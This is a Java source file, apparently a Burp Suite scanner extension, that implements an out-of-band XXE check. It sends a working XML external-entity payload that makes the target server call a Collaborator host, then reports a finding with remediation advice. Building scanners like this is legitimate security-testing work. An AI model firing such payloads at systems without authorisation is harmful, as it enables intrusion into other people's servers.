package com.offensia.burp.checks;

import burp.api.montoya.collaborator.CollaboratorClient;
import burp.api.montoya.collaborator.CollaboratorPayload;
import burp.api.montoya.collaborator.Interaction;
import burp.api.montoya.collaborator.InteractionFilter;
import burp.api.montoya.http.Http;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.http.message.requests.HttpRequest;
import burp.api.montoya.scanner.AuditResult;
import burp.api.montoya.scanner.audit.insertionpoint.AuditInsertionPoint;
import burp.api.montoya.scanner.audit.issues.AuditIssue;
import burp.api.montoya.scanner.audit.issues.AuditIssueConfidence;
import burp.api.montoya.scanner.audit.issues.AuditIssueSeverity;
import burp.api.montoya.scanner.scancheck.ActiveScanCheck;

import java.util.List;

/**
 * Out-of-band XXE: when the request carries XML, replace the body with a
 * well-formed document that declares an external entity pointing at a unique
 * Collaborator host. A DNS/HTTP interaction confirms external-entity resolution.
 * Registered PER_REQUEST; it only fires on XML requests.
 */
public class XxeOobCheck implements ActiveScanCheck {

    private final CollaboratorClient collaborator;

    public XxeOobCheck(CollaboratorClient collaborator) {
        this.collaborator = collaborator;
    }

    @Override
    public String checkName() {
        return "OffensIA XML external entity (out-of-band)";
    }

    @Override
    public AuditResult doCheck(HttpRequestResponse baseRequestResponse, AuditInsertionPoint insertionPoint, Http http) {
        HttpRequest request = baseRequestResponse.request();
        String contentType = request.headerValue("Content-Type");
        String body = request.bodyToString();
        boolean looksXml = (contentType != null && contentType.toLowerCase().contains("xml"))
                || (body != null && body.trim().startsWith("<"));
        if (!looksXml) {
            return AuditResult.auditResult(List.of());
        }

        CollaboratorPayload payload = collaborator.generatePayload();
        String host = payload.toString();
        String xxe = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
                + "<!DOCTYPE offensia [<!ENTITY xxe SYSTEM \"http://" + host + "/x\">]>"
                + "<offensia>&xxe;</offensia>";
        HttpRequest probe = request.withBody(xxe);
        if (contentType == null) probe = probe.withHeader("Content-Type", "application/xml");
        HttpRequestResponse result = http.sendRequest(probe);

        for (int attempt = 0; attempt < 8; attempt++) {
            try {
                Thread.sleep(1000);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            }
            List<Interaction> interactions =
                    collaborator.getInteractions(InteractionFilter.interactionPayloadFilter(host));
            if (!interactions.isEmpty()) {
                AuditIssue issue = AuditIssue.auditIssue(
                        "XML external entity (XXE) — out-of-band",
                        "An XML document declaring an external entity pointing at a unique Collaborator host (`" + host
                                + "`) was resolved by the server, confirming XXE. No local files were exfiltrated by this probe.",
                        "Disable external entity and DTD processing in the XML parser (set FEATURE_SECURE_PROCESSING, "
                                + "disallow-doctype-decl).",
                        request.url(),
                        AuditIssueSeverity.HIGH, AuditIssueConfidence.CERTAIN,
                        "Confirmed server-side out-of-band interaction from an injected external entity.", null,
                        AuditIssueSeverity.HIGH, result);
                return AuditResult.auditResult(issue);
            }
        }
        return AuditResult.auditResult(List.of());
    }
}
